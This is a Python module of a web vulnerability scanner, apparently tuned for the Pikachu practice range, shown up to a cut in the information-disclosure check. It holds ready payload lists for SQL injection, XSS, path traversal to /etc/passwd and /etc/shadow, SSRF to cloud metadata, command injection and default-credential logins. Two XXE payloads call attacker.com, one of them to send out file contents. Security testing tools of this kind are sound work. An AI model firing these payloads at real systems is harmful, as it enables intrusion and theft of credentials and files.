"""
YunseeScan Tools - Basic Vulnerability Scanner Module (Quick Scan Phase)

This module implements basic vulnerability detection for the quick scan phase,
including SQL injection, XSS, directory traversal, and authentication bypass
detection.

Enhanced version with improved payload libraries and detection algorithms.
"""

import asyncio
import re
import time
import urllib.parse
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse, urljoin, parse_qs, urlunparse
import random
import string

# Import rich for progress bars
try:
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn, TimeElapsedColumn
    from rich.console import Console
    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False

# Import enhanced scanner
try:
    from .enhanced_vuln_scanner import EnhancedVulnerabilityScanner
    ENHANCED_SCANNER_AVAILABLE = True
except ImportError:
    ENHANCED_SCANNER_AVAILABLE = False

# Import local modules
try:
    from core.logger import get_logger
    from core.exceptions import YunseeScanException
    from utils.http_client import HTTPClient
    from utils.url_parser import URLParser
except ImportError:
    # Fallback for direct execution
    import logging
    get_logger = lambda: logging.getLogger(__name__)


class BasicVulnerabilityScanner:
    """
    Basic vulnerability scanner module for quick scan phase.

    This module performs quick detection of common vulnerabilities:
    - SQL Injection (Error-based and Boolean-based)
    - Cross-Site Scripting (XSS)
    - Directory/Path Traversal
    - Authentication Bypass
    - Information Disclosure
    """

    # Enhanced SQL injection payloads - 针对皮卡丘靶场优化
    SQL_PAYLOADS = [
        # 基础注入测试 - 皮卡丘靶场常用
        "'", '"', "1'", '1"', "1' or '1'='1", '1" or "1"="1',
        "1' or 1=1--", '1" or 1=1--', "1' or 1=1#", '1" or 1=1#',
        "' or '1'='1", '" or "1"="1', "' or 1=1--", '" or 1=1--',
        "' or 1=1#", '" or 1=1#', "admin'--", 'admin"--',

        # 联合查询注入 - 皮卡丘靶场支持
        "1' union select 1,2--", "1' union select 1,2,3--",
        "1' union select 1,2,3,4--", "1' union select 1,2,3,4,5--",
        "1' union select null,null--", "1' union select null,null,null--",
        "1' union select user(),database()--", "1' union select version(),@@version--",
        "1' union select table_name,column_name from information_schema.columns--",

        # 报错注入 - 皮卡丘靶场常见
        "1' and extractvalue(1,concat(0x7e,database(),0x7e))--",
        "1' and updatexml(1,concat(0x7e,user(),0x7e),1)--",
        "1' and (select count(*) from information_schema.tables group by concat(version(),floor(rand(0)*2)))--",
        "1' and 1=convert(int,(select @@version))--",

        # 时间盲注 - 降低延迟时间
        "1' and sleep(3)--", "1' or sleep(3)--",
        "1' and if(1=1,sleep(3),0)--", "1' and if(length(database())>0,sleep(3),0)--",
        "1'; waitfor delay '00:00:03'--", "1' or waitfor delay '00:00:03'--",

        # 布尔盲注 - 皮卡丘靶场常用
        "1' and 1=1--", "1' and 1=2--", "1' and 'a'='a'--", "1' and 'a'='b'--",
        "1' and length(database())>0--", "1' and length(database())>100--",
        "1' and ascii(substring(database(),1,1))>64--",
        "1' and ascii(substring(user(),1,1))>64--",

        # 数字型注入
        "1 or 1=1", "1 and 1=1", "1 and 1=2", "1 or 1=2",
        "1 union select 1,2", "1 union select null,null",
        "1 and sleep(3)", "1 or sleep(3)",

        # 搜索型注入
        "%' or 1=1--", "%' or '1'='1'--", "test%' or 1=1--",
        "') or 1=1--", "\") or 1=1--", "test') or 1=1--",

        # 插入/更新注入
        "', (select database()))#", "', (select user()))#",
        "', 1)#", "', 'admin')#",

        # 宽字节注入
        "1%df' or 1=1--", "1%df' union select 1,2--",

        # 二次注入相关
        "admin'", "test'", "user'", "guest'",

        # NoSQL注入
        "[$ne]", "[$regex]", "[$where]", "[$exists]",
        "'; return true; var x='", "'; return 1==1; var x='",

        # 其他常见payload
        "' having 1=1--", "' group by 1--", "' order by 1--",
        "' limit 1--", "' into outfile '/tmp/test'--"
    ]

    # Enhanced XSS payloads - 针对皮卡丘靶场优化
    XSS_PAYLOADS = [
        # 基础XSS - 皮卡丘靶场常用
        "<script>alert('xss')</script>",
        "<script>alert(1)</script>",
        "<script>alert(document.cookie)</script>",
        "<script>alert(document.domain)</script>",
        "<script>prompt(1)</script>",
        "<script>confirm(1)</script>",

        # 事件处理器 - 皮卡丘靶场支持
        "<img src=x onerror=alert('xss')>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert('xss')>",
        "<svg onload=alert(1)>",
        "<body onload=alert('xss')>",
        "<iframe src=javascript:alert('xss')>",
        "<input onfocus=alert('xss') autofocus>",
        "<select onfocus=alert('xss') autofocus>",
        "<details open ontoggle=alert('xss')>",
        "<marquee onstart=alert('xss')>",
        "<video><source onerror=alert('xss')>",
        "<audio src=x onerror=alert('xss')>",

        # JavaScript URL
        "javascript:alert('xss')",
        "javascript:alert(1)",
        "javascript:prompt(1)",
        "javascript:confirm(1)",

        # 上下文相关payload
        "\"onmouseover=alert('xss')\"",
        "'onmouseover=alert('xss')'",
        "onmouseover=alert('xss')",
        "\"><script>alert('xss')</script>",
        "'><script>alert('xss')</script>",
        "\"><img src=x onerror=alert('xss')>",
        "'><img src=x onerror=alert('xss')>",

        # 编码绕过
        "%3Cscript%3Ealert('xss')%3C/script%3E",
        "&lt;script&gt;alert('xss')&lt;/script&gt;",
        "&#60;script&#62;alert('xss')&#60;/script&#62;",
        "&#x3C;script&#x3E;alert('xss')&#x3C;/script&#x3E;",

        # 大小写绕过
        "<ScRiPt>alert('xss')</ScRiPt>",
        "<SCRIPT>alert('xss')</SCRIPT>",
        "<IMG SRC=x ONERROR=alert('xss')>",

        # 过滤器绕过
        "<script>alert(String.fromCharCode(120,115,115))</script>",
        "';alert('xss');//",
        "\";alert('xss');//",
        "<script>eval('al'+'ert(\"xss\")')</script>",
        "<script>window['alert']('xss')</script>",
        "<script>alert`xss`</script>",
        "<script>alert(/xss/)</script>",

        # 无引号payload
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",

        # DOM XSS
        "<img src=x onerror=eval(atob('YWxlcnQoJ3hzcycpOw=='))>",
        "<svg><script>alert('xss')</script></svg>",

        # 表单相关
        "<form><button formaction=javascript:alert('xss')>",
        "<form><input formaction=javascript:alert('xss')>",

        # 其他标签
        "<object data=javascript:alert('xss')>",
        "<embed src=javascript:alert('xss')>",
        "<applet code=javascript:alert('xss')>",
        "<meta http-equiv=refresh content=0;url=javascript:alert('xss')>",
        "<link rel=stylesheet href=javascript:alert('xss')>",

        # 简单测试
        "<script>alert('test')</script>",
        "<img src=x onerror=alert('test')>",
        "test<script>alert('xss')</script>test"
    ]

    # Directory traversal payloads
    TRAVERSAL_PAYLOADS = [
        # Basic traversal
        "../", "..\\", "....//", "....\\\\",

        # Deep traversal
        "../../../etc/passwd", "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "../../../etc/shadow", "..\\..\\..\\boot.ini",

        # Encoded traversal
        "%2e%2e%2f", "%2e%2e%5c", "%252e%252e%252f",
        "..%2f", "..%5c", "..%252f",

        # Unicode traversal
        "..%c0%af", "..%c1%9c", "..%c0%9v",

        # Null byte
        "../../../etc/passwd%00", "..\\..\\..\\boot.ini%00"
    ]

    # Enhanced Authentication bypass payloads
    AUTH_BYPASS_PAYLOADS = [
        # SQL injection in login
        {"username": "admin' --", "password": "anything"},
        {"username": "admin' OR '1'='1' --", "password": "anything"},
        {"username": "admin", "password": "' OR '1'='1' --"},
        {"username": "' OR 1=1 --", "password": "' OR 1=1 --"},
        {"username": "admin'/*", "password": "*/OR/*", "comment": "*/1=1--"},
        {"username": "admin' UNION SELECT 1--", "password": "anything"},

        # NoSQL injection
        {"username": {"$ne": None}, "password": {"$ne": None}},
        {"username": {"$regex": ".*"}, "password": {"$regex": ".*"}},
        {"username": "admin", "password": {"$ne": ""}},

        # Default credentials
        {"username": "admin", "password": "admin"},
        {"username": "admin", "password": "password"},
        {"username": "admin", "password": "123456"},
        {"username": "root", "password": "root"},
        {"username": "test", "password": "test"},
        {"username": "guest", "password": "guest"},
        {"username": "administrator", "password": "administrator"},
        {"username": "user", "password": "user"},
        {"username": "demo", "password": "demo"},

        # Empty credentials
        {"username": "", "password": ""},
        {"username": "admin", "password": ""},
        {"username": "", "password": "admin"},

        # Common weak passwords
        {"username": "admin", "password": "admin123"},
        {"username": "admin", "password": "password123"},
        {"username": "admin", "password": "qwerty"},
        {"username": "admin", "password": "12345"}
    ]

    # SSRF payloads
    SSRF_PAYLOADS = [
        # Internal network
        "http://127.0.0.1:80",
        "http://localhost:80",
        "http://0.0.0.0:80",
        "http://192.168.1.1",
        "http://10.0.0.1",
        "http://172.16.0.1",

        # Cloud metadata
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://169.254.169.254/metadata/instance",

        # Protocol bypass
        "file:///etc/passwd",
        "gopher://127.0.0.1:80",
        "dict://127.0.0.1:80",
        "ftp://127.0.0.1",

        # Bypass techniques
        "http://127.1:80",
        "http://0177.0.0.1:80",
        "http://2130706433:80",
        "http://[::1]:80"
    ]

    # Command injection payloads
    COMMAND_INJECTION_PAYLOADS = [
        # Basic command injection
        "; ls",
        "| ls",
        "& ls",
        "&& ls",
        "|| ls",
        "`ls`",
        "$(ls)",

        # Windows commands
        "; dir",
        "| dir",
        "& dir",
        "&& dir",
        "|| dir",

        # Time-based detection
        "; sleep 5",
        "| sleep 5",
        "&& sleep 5",
        "; ping -c 5 127.0.0.1",
        "| ping -c 5 127.0.0.1",

        # Advanced payloads
        "; cat /etc/passwd",
        "| cat /etc/passwd",
        "; whoami",
        "| whoami",
        "; id",
        "| id"
    ]

    # XXE payloads
    XXE_PAYLOADS = [
        # Basic XXE
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://127.0.0.1:80">]><root>&test;</root>',

        # Blind XXE
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext SYSTEM "http://attacker.com/evil.dtd"> %ext;]><root></root>',

        # Parameter entity
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM \'http://attacker.com/?x=%file;\'>">%eval;%exfiltrate;]><root></root>'
    ]

    # Error patterns that indicate vulnerabilities - 针对皮卡丘靶场优化
    ERROR_PATTERNS = {
        'sql_injection': [
            # MySQL错误模式 - 皮卡丘靶场常见
            r'mysql_fetch_array\(\)',
            r'mysql_fetch_assoc\(\)',
            r'mysql_fetch_row\(\)',
            r'mysql_num_rows\(\)',
            r'mysql_result\(\)',
            r'mysql_connect\(\)',
            r'mysql_query\(\)',
            r'You have an error in your SQL syntax',
            r'MySQL server version for the right syntax',
            r'mysql_error\(\)',
            r'Warning.*mysql_.*',
            r'valid MySQL result',
            r'MySqlClient\.',
            r'com\.mysql\.jdbc',
            r'Zend_Db_(Adapter|Statement)_Mysqli_Exception',
            r'Pdo[./_\\]Mysql',
            r'MySqlException',
            r'SQLSTATE\[HY000\]',
            r'SQLSTATE\[42000\]',
            r'SQLSTATE\[42S02\]',

            # 其他数据库错误
            r'ORA-\d{5}',
            r'Microsoft.*ODBC.*SQL Server',
            r'PostgreSQL.*ERROR',
            r'Oracle error',
            r'Oracle.*Driver',
            r'Warning.*oci_.*',
            r'Warning.*pg_.*',
            r'Microsoft OLE DB Provider for ODBC Drivers',
            r'Microsoft JET Database Engine',
            r'SQLServer JDBC Driver',

            # 皮卡丘靶场特有的错误信息
            r'SQL syntax.*near',
            r'Unclosed quotation mark',
            r'Incorrect syntax near',
            r'Invalid column name',
            r'Table.*doesn\'t exist',
            r'Unknown column.*in.*field list',
            r'Duplicate entry.*for key',
            r'Data truncated for column'
        ],
        'path_traversal': [
            # Linux/Unix文件系统
            r'root:.*:0:0:',
            r'/bin/bash',
            r'/bin/sh',
            r'etc/passwd',
            r'etc/shadow',
            r'etc/hosts',
            r'proc/version',
            r'proc/self/environ',

            # Windows文件系统
            r'\[boot loader\]',
            r'<DIR>',
            r'Volume.*Serial Number',
            r'Directory of C:\\',
            r'boot.ini',
            r'win.ini',
            r'system32',
            r'WINDOWS',

            # 皮卡丘靶场可能的文件内容
            r'<?php',
            r'<html>',
            r'<!DOCTYPE',
            r'config',
            r'database',
            r'password'
        ]
    }

    def __init__(self, config: Any, logger: Any, http_client: Any):
        """Initialize the BasicVulnerabilityScanner."""
        self.config = config
        self.logger = logger
        self.http_client = http_client
        self.console = Console() if RICH_AVAILABLE else None

        # Configuration
        self.timeout = config.get("scan.timeout", 10)
        self.max_retries = config.get("scan.max_retries", 2)
        self.delay_between_requests = config.get("scan.delay", 0.5)

        # Enhanced scanner option
        self.use_enhanced_scanner = config.get("scan.use_enhanced_scanner", True)

        # Initialize enhanced scanner if available and enabled
        self.enhanced_scanner = None
        if ENHANCED_SCANNER_AVAILABLE and self.use_enhanced_scanner:
            try:
                self.enhanced_scanner = EnhancedVulnerabilityScanner(config, logger, http_client)
                self.logger.info("Enhanced vulnerability scanner initialized")
            except Exception as e:
                self.logger.warning(f"Failed to initialize enhanced scanner: {e}")
                self.enhanced_scanner = None

    async def scan(self, target: str, show_progress: bool = True) -> Dict[str, Any]:
        """
        Perform basic vulnerability scanning.

        Args:
            target: Target URL
            show_progress: Whether to show progress bar

        Returns:
            Dictionary containing vulnerability scan results
        """
        start_time = time.time()

        try:
            # Use enhanced scanner if available and enabled
            if self.enhanced_scanner:
                # Let the enhanced scanner handle its own logging
                return await self.enhanced_scanner.scan(target, show_progress)

            # Fallback to basic scanner
            self.logger.info(f"Starting basic vulnerability scan for {target}")

            # Normalize target URL
            if not target.startswith(('http://', 'https://')):
                target = f"http://{target}"

            # Perform vulnerability scanning
            results = await self._perform_vulnerability_scan(target, show_progress)

            duration = time.time() - start_time

            # Generate analysis
            analysis = self._generate_analysis(results)

            return {
                "target": target,
                "scan_duration": duration,
                "status": "completed",
                "results": results,
                "analysis": analysis,
                "scanner_version": "basic_v1.0"
            }

        except Exception as e:
            self.logger.error(f"Basic vulnerability scan failed: {e}")
            return {
                "target": target,
                "scan_duration": time.time() - start_time,
                "status": "failed",
                "error": str(e),
                "results": {}
            }

    async def _perform_vulnerability_scan(self, target: str, show_progress: bool) -> Dict[str, Any]:
        """
        Perform the actual vulnerability scanning process.

        Args:
            target: Target URL
            show_progress: Whether to show progress

        Returns:
            Vulnerability scan results
        """
        results = {
            'sql_injection': [],
            'xss': [],
            'directory_traversal': [],
            'authentication_bypass': [],
            'information_disclosure': [],
            'summary': {}
        }

        # Define scanning tasks
        scan_tasks = [
            ("SQL Injection", self._test_sql_injection),
            ("XSS", self._test_xss),
            ("Directory Traversal", self._test_directory_traversal),
            ("Authentication Bypass", self._test_authentication_bypass),
            ("Information Disclosure", self._test_information_disclosure),
            ("SSRF", self._test_ssrf),
            ("Command Injection", self._test_command_injection),
            ("XXE", self._test_xxe),
            ("Form-based Vulnerabilities", self._test_form_vulnerabilities)
        ]

        if show_progress and RICH_AVAILABLE:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TaskProgressColumn(),
                TimeElapsedColumn(),
                console=self.console
            ) as progress:
                task = progress.add_task("Vulnerability scanning...", total=len(scan_tasks))

                for task_name, scan_func in scan_tasks:
                    progress.update(task, description=f"Testing {task_name}...")

                    try:
                        vuln_results = await scan_func(target)
                        category_key = task_name.lower().replace(' ', '_')
                        results[category_key] = vuln_results
                    except Exception as e:
                        self.logger.debug(f"Error testing {task_name}: {e}")
                        results[task_name.lower().replace(' ', '_')] = []

                    progress.update(task, advance=1)

                    # Add delay between different vulnerability tests
                    if self.delay_between_requests > 0:
                        await asyncio.sleep(self.delay_between_requests)
        else:
            # Run without progress bar
            for task_name, scan_func in scan_tasks:
                try:
                    vuln_results = await scan_func(target)
                    category_key = task_name.lower().replace(' ', '_')
                    results[category_key] = vuln_results
                except Exception as e:
                    self.logger.debug(f"Error testing {task_name}: {e}")
                    results[task_name.lower().replace(' ', '_')] = []

                if self.delay_between_requests > 0:
                    await asyncio.sleep(self.delay_between_requests)

        return results

    async def _test_sql_injection(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for SQL injection vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of SQL injection vulnerabilities found
        """
        vulnerabilities = []

        # Parse URL to extract parameters
        parsed_url = urlparse(target)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        params = parse_qs(parsed_url.query)

        if not params:
            # If no parameters in URL, try common parameter names
            test_params = ['id', 'user', 'page', 'category', 'search', 'q']
            for param in test_params:
                test_url = f"{base_url}?{param}=1"
                vulns = await self._test_sql_injection_on_url(test_url, param)
                vulnerabilities.extend(vulns)
        else:
            # Test existing parameters
            for param_name in params.keys():
                vulns = await self._test_sql_injection_on_url(target, param_name)
                vulnerabilities.extend(vulns)

        # 测试POST表单参数 - 皮卡丘靶场很多漏洞在POST表单中
        form_vulns = await self._test_sql_injection_on_forms(target)
        vulnerabilities.extend(form_vulns)

        return vulnerabilities

    async def _test_sql_injection_on_url(self, url: str, param_name: str) -> List[Dict[str, Any]]:
        """
        Test SQL injection on a specific URL parameter.

        Args:
            url: URL to test
            param_name: Parameter name to test

        Returns:
            List of vulnerabilities found
        """
        vulnerabilities = []

        # Get baseline response
        try:
            baseline_response = await self._make_request(url)
            if not baseline_response:
                return vulnerabilities

            baseline_content = baseline_response.get('content', '')
            baseline_status = baseline_response.get('status_code', 0)
            baseline_time = baseline_response.get('response_time', 0)

        except Exception as e:
            self.logger.debug(f"Failed to get baseline for {url}: {e}")
            return vulnerabilities

        # Test SQL injection payloads - 增加payload数量以提高检测率
        for payload in self.SQL_PAYLOADS[:25]:  # 增加到25个payload以提高皮卡丘靶场检测率
            try:
                # Inject payload into parameter
                test_url = self._inject_payload_in_url(url, param_name, payload)

                # Make request with payload
                response = await self._make_request(test_url)
                if not response:
                    continue

                # Analyze response for SQL injection indicators
                vuln_info = self._analyze_sql_response(
                    response, baseline_response, payload, param_name, test_url
                )

                if vuln_info:
                    vulnerabilities.append(vuln_info)
                    # 继续测试其他payload以发现更多注入点
                    # break  # 注释掉break，继续测试其他payload

                # Add small delay between requests
                await asyncio.sleep(0.05)  # 减少延迟以提高扫描速度

            except Exception as e:
                self.logger.debug(f"Error testing SQL payload {payload}: {e}")
                continue

        return vulnerabilities

    def _inject_payload_in_url(self, url: str, param_name: str, payload: str) -> str:
        """
        Inject payload into URL parameter.

        Args:
            url: Original URL
            param_name: Parameter to inject into
            payload: Payload to inject

        Returns:
            Modified URL with payload
        """
        parsed_url = urlparse(url)
        params = parse_qs(parsed_url.query, keep_blank_values=True)

        # If parameter exists, modify it; otherwise add it
        if param_name in params:
            params[param_name] = [payload]
        else:
            params[param_name] = [payload]

        # Reconstruct URL
        new_query = urllib.parse.urlencode(params, doseq=True)
        new_url = urlunparse((
            parsed_url.scheme,
            parsed_url.netloc,
            parsed_url.path,
            parsed_url.params,
            new_query,
            parsed_url.fragment
        ))

        return new_url

    def _analyze_sql_response(self, response: Dict, baseline: Dict, payload: str, param: str, url: str) -> Optional[Dict[str, Any]]:
        """
        Analyze response for SQL injection indicators.

        Args:
            response: Response from payload request
            baseline: Baseline response
            payload: SQL payload used
            param: Parameter tested
            url: Test URL

        Returns:
            Vulnerability information if found, None otherwise
        """
        content = response.get('content', '')
        status_code = response.get('status_code', 0)
        response_time = response.get('response_time', 0)

        baseline_content = baseline.get('content', '')
        baseline_status = baseline.get('status_code', 0)
        baseline_time = baseline.get('response_time', 0)

        # Check for SQL error patterns
        for pattern in self.ERROR_PATTERNS['sql_injection']:
            if re.search(pattern, content, re.IGNORECASE):
                return {
                    'type': 'SQL Injection',
                    'severity': 'High',
                    'parameter': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f"SQL error pattern found: {pattern}",
                    'method': 'Error-based',
                    'description': 'SQL injection vulnerability detected through error messages'
                }

        # Check for time-based SQL injection - 降低阈值以适应皮卡丘靶场
        if 'sleep' in payload.lower() or 'waitfor' in payload.lower():
            if response_time > baseline_time + 2.5:  # 降低到2.5秒以提高检测率
                return {
                    'type': 'SQL Injection',
                    'severity': 'High',
                    'parameter': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f"Response time: {response_time:.2f}s vs baseline: {baseline_time:.2f}s",
                    'method': 'Time-based',
                    'description': 'Time-based SQL injection vulnerability detected'
                }

        # Check for boolean-based SQL injection
        if ("'1'='1'" in payload or '"1"="1"' in payload) and status_code == 200:
            # Simple heuristic: if content length differs significantly
            content_diff = abs(len(content) - len(baseline_content))
            if content_diff > 100:  # Significant content difference
                return {
                    'type': 'SQL Injection',
                    'severity': 'High',
                    'parameter': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f"Content length difference: {content_diff} bytes",
                    'method': 'Boolean-based',
                    'description': 'Boolean-based SQL injection vulnerability detected'
                }

        return None

    async def _test_xss(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for XSS vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of XSS vulnerabilities found
        """
        vulnerabilities = []

        # Parse URL to extract parameters
        parsed_url = urlparse(target)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        params = parse_qs(parsed_url.query)

        if not params:
            # Test common parameter names
            test_params = ['q', 'search', 'query', 'name', 'comment', 'message']
            for param in test_params:
                test_url = f"{base_url}?{param}=test"
                vulns = await self._test_xss_on_parameter(test_url, param)
                vulnerabilities.extend(vulns)
        else:
            # Test existing parameters
            for param_name in params.keys():
                vulns = await self._test_xss_on_parameter(target, param_name)
                vulnerabilities.extend(vulns)

        return vulnerabilities

    async def _test_xss_on_parameter(self, url: str, param_name: str) -> List[Dict[str, Any]]:
        """
        Test XSS on a specific parameter.

        Args:
            url: URL to test
            param_name: Parameter name to test

        Returns:
            List of XSS vulnerabilities found
        """
        vulnerabilities = []

        # Test XSS payloads - 增加payload数量以提高检测率
        for payload in self.XSS_PAYLOADS[:20]:  # 增加到20个payload
            try:
                # Inject XSS payload
                test_url = self._inject_payload_in_url(url, param_name, payload)

                # Make request
                response = await self._make_request(test_url)
                if not response:
                    continue

                content = response.get('content', '')

                # Check if payload is reflected in response - 改进检测逻辑
                if payload in content or self._check_xss_reflection(content, payload):
                    # Check if it's in a dangerous context
                    if self._is_dangerous_xss_context(content, payload):
                        vulnerabilities.append({
                            'type': 'Cross-Site Scripting (XSS)',
                            'severity': 'Medium',
                            'parameter': param_name,
                            'payload': payload,
                            'url': test_url,
                            'evidence': f"Payload reflected in response: {payload[:50]}...",
                            'method': 'Reflected',
                            'description': 'Reflected XSS vulnerability detected'
                        })
                        # 继续测试其他payload以发现更多XSS点
                        # break  # 注释掉break，继续测试

                await asyncio.sleep(0.05)  # 减少延迟

            except Exception as e:
                self.logger.debug(f"Error testing XSS payload {payload}: {e}")
                continue

        return vulnerabilities

    def _check_xss_reflection(self, content: str, payload: str) -> bool:
        """
        检查XSS payload是否在响应中反射 - 改进的检测逻辑

        Args:
            content: 响应内容
            payload: XSS payload

        Returns:
            True if payload is reflected
        """
        # 检查原始payload
        if payload in content:
            return True

        # 检查HTML编码的payload
        import html
        encoded_payload = html.escape(payload)
        if encoded_payload in content:
            return True

        # 检查URL编码的payload
        import urllib.parse
        url_encoded = urllib.parse.quote(payload)
        if url_encoded in content:
            return True

        # 检查部分反射
        if len(payload) > 10:
            # 检查payload的关键部分是否反射
            key_parts = ['alert', 'script', 'onerror', 'onload', 'javascript']
            for part in key_parts:
                if part in payload.lower() and part in content.lower():
                    return True

        return False

    def _is_dangerous_xss_context(self, content: str, payload: str) -> bool:
        """
        Check if XSS payload is in a dangerous context.

        Args:
            content: Response content
            payload: XSS payload

        Returns:
            True if in dangerous context
        """
        # Simple heuristic: check if payload is not properly encoded
        dangerous_contexts = [
            f'<script>{payload}</script>',
            f'<script>{payload}',
            f'{payload}</script>',
            f'onerror={payload}',
            f'onload={payload}',
            f'href="javascript:{payload}"'
        ]

        for context in dangerous_contexts:
            if context in content:
                return True

        # Check if payload contains script tags and they're not encoded
        if '<script>' in payload.lower() and '&lt;script&gt;' not in content.lower():
            return True

        return False

    async def _test_directory_traversal(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for directory traversal vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of directory traversal vulnerabilities found
        """
        vulnerabilities = []

        # Parse URL to extract parameters
        parsed_url = urlparse(target)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        params = parse_qs(parsed_url.query)

        if not params:
            # Test common file parameters
            test_params = ['file', 'page', 'include', 'path', 'doc', 'document']
            for param in test_params:
                test_url = f"{base_url}?{param}=index.html"
                vulns = await self._test_traversal_on_parameter(test_url, param)
                vulnerabilities.extend(vulns)
        else:
            # Test existing parameters
            for param_name in params.keys():
                vulns = await self._test_traversal_on_parameter(target, param_name)
                vulnerabilities.extend(vulns)

        return vulnerabilities

    async def _test_traversal_on_parameter(self, url: str, param_name: str) -> List[Dict[str, Any]]:
        """
        Test directory traversal on a specific parameter.

        Args:
            url: URL to test
            param_name: Parameter name to test

        Returns:
            List of directory traversal vulnerabilities found
        """
        vulnerabilities = []

        # Test directory traversal payloads
        for payload in self.TRAVERSAL_PAYLOADS[:10]:  # Limit for quick scan
            try:
                # Inject traversal payload
                test_url = self._inject_payload_in_url(url, param_name, payload)

                # Make request
                response = await self._make_request(test_url)
                if not response:
                    continue

                content = response.get('content', '')

                # Check for directory traversal indicators
                for pattern in self.ERROR_PATTERNS['path_traversal']:
                    if re.search(pattern, content, re.IGNORECASE):
                        vulnerabilities.append({
                            'type': 'Directory Traversal',
                            'severity': 'High',
                            'parameter': param_name,
                            'payload': payload,
                            'url': test_url,
                            'evidence': f"Path traversal pattern found: {pattern}",
                            'method': 'File inclusion',
                            'description': 'Directory traversal vulnerability detected'
                        })
                        return vulnerabilities  # Found vulnerability

                await asyncio.sleep(0.1)

            except Exception as e:
                self.logger.debug(f"Error testing traversal payload {payload}: {e}")
                continue

        return vulnerabilities

    async def _test_authentication_bypass(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for authentication bypass vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of authentication bypass vulnerabilities found
        """
        vulnerabilities = []

        # Look for login forms or admin panels
        login_paths = ['/login', '/admin', '/administrator', '/wp-admin', '/signin']

        for path in login_paths:
            login_url = urljoin(target, path)

            try:
                # Check if login page exists
                response = await self._make_request(login_url)
                if not response or response.get('status_code') not in [200, 302]:
                    continue

                content = response.get('content', '')

                # Look for login forms
                if self._has_login_form(content):
                    # Test authentication bypass
                    bypass_vulns = await self._test_auth_bypass_on_form(login_url)
                    vulnerabilities.extend(bypass_vulns)

            except Exception as e:
                self.logger.debug(f"Error testing auth bypass on {login_url}: {e}")
                continue

        return vulnerabilities

    def _has_login_form(self, content: str) -> bool:
        """
        Check if content contains a login form.

        Args:
            content: HTML content

        Returns:
            True if login form found
        """
        login_indicators = [
            'type="password"',
            'name="password"',
            'name="username"',
            'name="login"',
            'id="password"',
            'id="username"',
            'class="login"'
        ]

        content_lower = content.lower()
        return any(indicator in content_lower for indicator in login_indicators)

    async def _test_auth_bypass_on_form(self, login_url: str) -> List[Dict[str, Any]]:
        """
        Test authentication bypass on a login form.

        Args:
            login_url: Login form URL

        Returns:
            List of authentication bypass vulnerabilities found
        """
        vulnerabilities = []

        # Test a few authentication bypass payloads
        for payload_data in self.AUTH_BYPASS_PAYLOADS[:5]:  # Limit for quick scan
            try:
                # Make POST request with bypass payload
                response = await self._make_post_request(login_url, payload_data)
                if not response:
                    continue

                status_code = response.get('status_code', 0)
                content = response.get('content', '')

                # Check for successful bypass indicators
                if self._indicates_successful_login(status_code, content):
                    vulnerabilities.append({
                        'type': 'Authentication Bypass',
                        'severity': 'Critical',
                        'parameter': 'login_form',
                        'payload': str(payload_data),
                        'url': login_url,
                        'evidence': f"Status: {status_code}, successful login indicators found",
                        'method': 'SQL injection in login',
                        'description': 'Authentication bypass vulnerability detected'
                    })
                    break  # Found bypass, no need to test more

                await asyncio.sleep(0.2)

            except Exception as e:
                self.logger.debug(f"Error testing auth bypass payload {payload_data}: {e}")
                continue

        return vulnerabilities

    def _indicates_successful_login(self, status_code: int, content: str) -> bool:
        """
        Check if response indicates successful login.

        Args:
            status_code: HTTP status code
            content: Response content

        Returns:
            True if successful login detected
        """
        # Check for redirect (common after successful login)
        if status_code in [302, 301]:
            return True

        # Check for success indicators in content
        success_indicators = [
            'dashboard', 'welcome', 'logout', 'profile',
            'admin panel', 'control panel', 'settings'
        ]

        content_lower = content.lower()
        return any(indicator in content_lower for indicator in success_indicators)

    async def _test_information_disclosure(self, target: str) -> List[Dict[str, Any]]:
        """
        Test for information disclosure vulnerabilities.

        Args:
            target: Target URL

        Returns:
            List of information disclosure vulnerabilities found
        """
        vulnerabilities = []

        # Test common information disclosure paths
        disclosure_paths = [
            '/.env', '/config.php', '/wp-config.php', '/database.yml',
            '/phpinfo.php', '/info.php', '/test.php', '/debug.php',
            '/.git/config', '/.svn/entries', '/backup.sql', '/dump.sql'
        ]

        for path in disclosure_paths:
            try:
                test_url = urljoin(target, path)
                response = await self._make_request(test_url)

                if response and response.get('status_code') == 200:
                    content = response.get('content', '')

                    # Check for sensitive information
                    if self._contains_sensitive_info(content, path):
                        vulnerabilities.append({
                            'type': 'Information Disclosure',
                            'severity': 'Medium',
                            'parameter': 'file_access',
                            'payload': path,
                            'url': test_url,
                            'evidence': f"Sensitive file accessible: {path}",
                            'method': 'Direct access',
                            'description': f'Sensitive file {path} is publicly accessible'
                        })

                await asyncio.sleep(0.1)

            except Exception as e:
                self.logger.debug(f"Error testing disclosure path {path}: {e}")
